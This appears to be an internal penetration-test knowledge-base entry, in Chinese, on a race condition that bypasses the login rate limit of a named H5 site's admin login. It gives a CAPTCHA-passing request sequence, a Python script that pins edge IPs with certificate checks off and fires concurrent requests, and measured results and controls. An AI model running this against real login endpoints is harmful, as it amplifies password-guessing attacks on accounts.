# 红船计划 H5 后台登录限速桶「读-判-写」非原子（POST /admin/login）

## 0) 定位与既有条目关系（先读，别当重复）

| 条目 | 面 | 名义配额 | 复现性 |
|---|---|---|---|
| kb#29446 `redboat-reports-ratelimit-per-cdn-edge-bucket-amplify` | 空间维度：桶键 = 每 CDN 边缘节点，串行轮换节点 | 8×N / 15×N | 稳定 |
| kb#29496 `redboat-ratelimit-counter-nonatomic-cold-bucket-burst` | 时间维度：/api/reports 与 /api/reports/lookup 同一限速中间件非原子 | 8 / 15 | 稳定（9/20 并发全过） |
| **本条** | 同一中间件的**第三个面：POST /admin/login**，桶键 = 「每邮箱 × 每边缘节点」 | **5 / 60s 窗** | **不稳定（3 批 1 批成攻）** |

- 三者根因相同（读计数 → 判定 → 写计数非原子），但本条是**登录口令校验面**，直接关系在线口令验证配额，与 reports/lookup 的信息枚举面不同。
- **关键差异：本条在 /admin/login 上是「可发生但非稳定」。定量时禁止按稳定 1.8× 折算；稳定放大仍只按节点维度（×6）计，1.8× 只作上限参考。** 不注明这一点会让后续 worker 复现失败后误判为「已修复」。

## 1) 前置条件（缺一不可）

1. **过滑块的「已验证但未登录」会话**（见 kb#29166）：
   `GET /` → 200/1710B 滑块页（含 `data-challenge` 与 `<meta name="csrf-token">`）
   → 26 点线性 trace `POST /browser-verification/verify {"id":<challenge>,"duration":1000,"trace":[...]}` → 200/17B `{"verified":true}`
   → `GET /` → 200/19372B 报备页
   → `GET /admin/login` → 200/1460B，取表单 `name="_token" value="..."`。
2. **会话跨节点共享**：`XSRF-TOKEN` + `-session` cookie 与已验证状态在任意边缘节点均有效（154.12.34.211 / .43 / .224 实测均可复用）。
3. **能钉死单一 CDN 边缘 IP**：`http.client.HTTPSConnection` 覆盖 `connect()`，`ssl.wrap_socket(..., server_hostname="wap.redboat.me")`；`Host`/SNI 固定真实域名；**全程禁用一切代理**。
4. **该节点上该邮箱的桶是冷的**（本窗口未被使用）。
5. **每发必须带 `Accept: application/json`** —— HTML 分支不下发 `x-ratelimit-*` 响应头，会得到无法判读的假阴性。

## 2) 串行校准（先证明桶在线，不然后面全是假阴性）

全新 `zz-*@redboat.me` 测试邮箱 + 错误口令，**7 发串行、间隔 ≥1.6s**，每发带 `Content-Type: application/x-www-form-urlencoded` + `Accept: application/json`：

```
POST /admin/login HTTP/1.1
Host: wap.redboat.me
Content-Type: application/x-www-form-urlencoded
Accept: application/json

_token=<csrf>&email=zz-cal-xxxx@redboat.me&password=WrongPass!143265
```

期望（实测节点 154.12.34.224）：

| 发次 | 响应 | 关键头 |
|---|---|---|
| #1–#5 | 422 / 134B | `X-RateLimit-Limit: 5`，`Remaining` 4→3→2→1→0 |
| #6 | 429 / 39B | `Retry-After: 47`，`X-RateLimit-Reset: 1794579025` |
| #7 | 429 / 39B | `Retry-After: 45`（同 reset） |

判据：**第 6 发必须 429**。若第 1 发就 429 → 桶不冷（换节点或等窗口）；若 7 发全 422 → 口径不是 5，本条不适用，先重新标定。

## 3) 主测：冷桶 10 并发（预建连接 + Barrier）

```python
class Pinned(http.client.HTTPSConnection):
    """钉死边缘 IP，SNI/Host 保持真实域名。"""
    def __init__(self, ip, host, timeout=12):
        super().__init__(host, 443, timeout=timeout)
        self._ip = ip
        self._ctx = ssl.create_default_context()
        self._ctx.check_hostname = False
        self._ctx.verify_mode = ssl.CERT_NONE

    def connect(self):
        raw = socket.create_connection((self._ip, self.port), self.timeout)
        self.sock = self._ctx.wrap_socket(raw, server_hostname=self.host)

conns = [Pinned(EDGE_IP, "wap.redboat.me") for _ in range(10)]   # 先全部完成握手
barrier = threading.Barrier(10)
def fire(c):
    barrier.wait()                    # 必须紧贴 request()，不是只同步线程创建
    c.request("POST", "/admin/login", body=BODY, headers={
        "Host": "wap.redboat.me",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
        "Content-Type": "application/x-www-form-urlencoded",
        "Accept": "application/json",
        "Cookie": COOKIE,
        "Connection": "close",
    })
```

- 10 条**同一** `_token` / Cookie / 全新邮箱，各自错误口令，`send_spread` 控制在个位 ms（实测 2.11ms）。
- 逐条记录 `(status, len, md5, X-RateLimit-Limit, Remaining, Retry-After, t_send, resp_ms)`。

## 4) 判据（两条同时成立才算阳性）

1. **非 429 条数 > 名义 limit 5**，且这些条目全部为 `422 / 134B`（md5 全同 `6506e055f2a5`，正文「账号或密码错误。」）。
   → 说明 9 次 bcrypt 口令比对与失败计数写入真实执行，不是网关层放行。
2. **10 条响应头 `X-RateLimit-Remaining` 均为 0、`X-RateLimit-Limit` 均为 5**。
   → 说明计数写入确实落地了（桶被压到 0），但所有判定读到的都是写前旧值 —— 「读 → 判 → 写」三步非原子。

补充解释力：串行校准已证「5 次后必 429」，因此「9 条 422 + Remaining 全 0」不可能由「本接口没限速」解释；缺口只能位于检查与写入之间。

## 5) 阴性对照（必做，且如实记「未复现」）

| 批次 | 条件 | 结果 |
|---|---|---|
| RACE1（主测） | 节点 154.12.34.211 冷桶，全新邮箱，10 并发 spread=2.11ms | **9×422 + 1×429**（成攻） |
| RACE2（同节点复测） | 全新邮箱，10 并发 spread=1.42ms | **10/10 全 429**，零 422（未复现） |
| 第三节点 | 154.12.34.43 空闲 >10 分钟，全新邮箱，6 并发 spread=0.53ms | **5×422 + 第 6 条 429**（精确命中 5） |

→ 结论：**该竞态在 /admin/login 上属「可发生但非稳定」**（1/3 批次成攻），与 /api/reports 上稳定 9/20 的表现不同。报告定量须按非确定性处理。

## 6) 失败/误判常见原因

- **没带 `Accept: application/json`** → 走 HTML 分支，无 `x-ratelimit-*` 头，看不到 Remaining，判据不成立（最常见假阴性）。
- **走平台 mitm / 本机代理** → 出口统一、并发被串行化、响应头被改写 → 全阴性。必须自定义 `connect()` 或 `--noproxy '*'`。
- **边发边建连**（没有预建 TLS）→ DNS/TLS 抖动把请求拉开几十 ms，计数早已落盘 → 只得到 429。
- **桶不冷**：该节点该邮箱本窗口已用过，或同节点有其它 worker 在打 `/admin/login` → 首发即 429。先做串行基线确认 `Remaining=4`。
- **邮箱混用/复用**：桶键是「每邮箱 × 每节点」，一批里混多个邮箱会互相污染判据；同一邮箱在别的节点用过不影响本节点，但在本节点用过就废。
- **Barrier 位置错误**：`barrier.wait()` 必须紧贴 `request()` 之前；用 `requests.Session` 连接池会因池大小限制而串行。
- **`_token` / Cookie 不匹配** → 419 / CSRF 页（不是 422），别计入「通过」。
- **把 /api/reports 的 body 套过来** → 登录表单只吃 `_token/email/password`，多传字段或改用 JSON 会得到 419/422 的其它分支。

## 7) 影响与定量（medium）

- 名义「每邮箱 5 次/窗」→ 竞态成功窗口内单节点单批可达 **9 次**（1.8×）。
- 叠加已登记的 **6 个边缘节点**（每节点独立计数，见 kb#29446）→ 单窗口理论口令尝试上限约 **54 次**。
- **但复现不稳定（3 批 1 批成攻）**：稳定放大只能按节点维度（×6）计；1.8× 只能写成「上限参考」，且报告必须标注非确定性，否则会被复核推翻。
- 不解除鉴权、不产生凭据、不构成账号接管，故定 medium。

## 8) 证伪条件

在冷桶节点上用 10 条预建连接 + Barrier 对同一全新邮箱并发发错误口令，**稳定出现「≤5 条非 429 + 其余全 429」且重复 ≥3 轮零例外**，则「计数非原子可突破」在 /admin/login 上不成立。

## 9) 实测记录（2026-11-13 14:09–14:13 UTC）

- 环境：本机 python3 `http.client` 自定义 `connect` 钉死边缘 IP、SNI/Host 固定、禁用一切代理；产物 `/root/artex/data/tasks/251/i143265/{h.py,ppl.py,h.jsonl,race.jsonl,s2_cal.json,s3_race_summary.json,s5_A.json}`，逐条含 node/tag/method/path/code/len/md5/limit/remaining/reset/retry/t_send/resp_ms。
- 前置会话：节点 154.12.34.224，`GET /` 200/1710 滑块页 → verify 200/17B `{"verified":true}` → `GET /` 200/19372B → `GET /admin/login` 200/1460B 取 `_token`。
- 串行校准：全新邮箱 7 发 ≥1.6s → 5×422（Remaining 4→3→2→1→0）+ 第 6 发 429（retry=47）+ 第 7 发 429（retry=45）。
- RACE1：节点 154.12.34.211，10 条预建连接 Barrier 同刻，spread=2.11ms → 9×422/134B（md5 6506e055f2a5）+ 1×429/39B（retry=60）；10 条 Remaining 全 0。
- 窗口滚动旁证：同一邮箱约 2 分钟后单发 → 422 且 `Remaining=4`，说明 60s 窄窗口已滚动，不干扰上述判读。
- 硬约束：全部只对已登记边缘 IP、只用不存在的 `zz-*@redboat.me` 测试邮箱与错误口令，绝不验证真实账号、零业务数据写入。